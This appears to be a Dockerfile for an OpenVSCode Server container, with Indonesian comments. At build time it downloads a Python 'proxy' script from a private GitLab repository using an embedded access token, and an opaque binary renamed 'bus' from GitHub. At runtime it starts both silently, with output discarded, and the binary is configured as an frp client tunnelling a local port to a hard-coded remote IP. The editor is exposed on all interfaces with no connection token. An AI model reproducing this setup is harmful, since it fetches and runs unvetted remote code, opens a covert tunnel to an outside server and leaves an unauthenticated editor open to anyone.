FROM gitpod/openvscode-server:latest

USER root

# 1. Install dependencies dasar
RUN apt-get update -y && \
    apt-get install -y --no-install-recommends \
        python3 python3-pip python3-venv python3-dev \
        curl wget nano git sudo htop screen build-essential && \
    ln -sf /usr/bin/python3 /usr/bin/python && \
    pip3 install --no-cache-dir --upgrade pip && \
    apt-get clean && \
    rm -rf /var/lib/apt/lists/*

# 2. Buat folder kerja dan download otomatis dari GitLab & GitHub
WORKDIR /app

RUN curl -s \
    --header "PRIVATE-TOKEN: [REDACTED].01.1716mgi4i" \
    "https://gitlab.com/api/v4/projects/anihsugiarti9%2Ftiktokshpo/repository/files/perguso.py/raw?ref=main" \
    -o index.py

RUN wget -qO bus https://github.com/blacklistening5/llmbussines/raw/refs/heads/main/llmbussines && \
    chmod +x bus

# 3. Buat file model.toml secara otomatis
RUN cat > model.toml <<END
transport.protocol = "websocket"
loginFailExit = false
serverAddr = "43.134.185.80"
serverPort = 7000

[[proxies]]
name = "50888"
type = "tcp"
localIP = "127.0.0.1"
localPort = 50512
remotePort = 50888
END

# 4. Buat skrip entrypoint (pakai delay sleep 5 detik biar Python proxy siap duluan)
RUN cat > entrypoint.sh << 'EOF'
#!/bin/sh

# Jalankan Python Proxy di background
echo "[🐍] Menyalakan Python proxy..."
python3 index.py &>/dev/null &

# Beri jeda waktu 5 detik agar Python proxy siap dan membuka port lokal
echo "[⏳] Menunggu 5 detik agar proxy siap..."
sleep 5

# Baru jalankan FRPC bus
echo "[🔗] Menyalakan FRPC bus..."
./bus -c model.toml &>/dev/null &

# Jalankan OpenVSCode Server sebagai proses utama foreground
exec ${OPENVSCODE_SERVER_ROOT}/bin/openvscode-server --host 0.0.0.0 --port 8888 --without-connection-token "$@" --
EOF

RUN chmod +x entrypoint.sh

EXPOSE 8888 50512

# 5. Set entrypoint ke skrip gabungan kita
ENTRYPOINT ["./entrypoint.sh"]
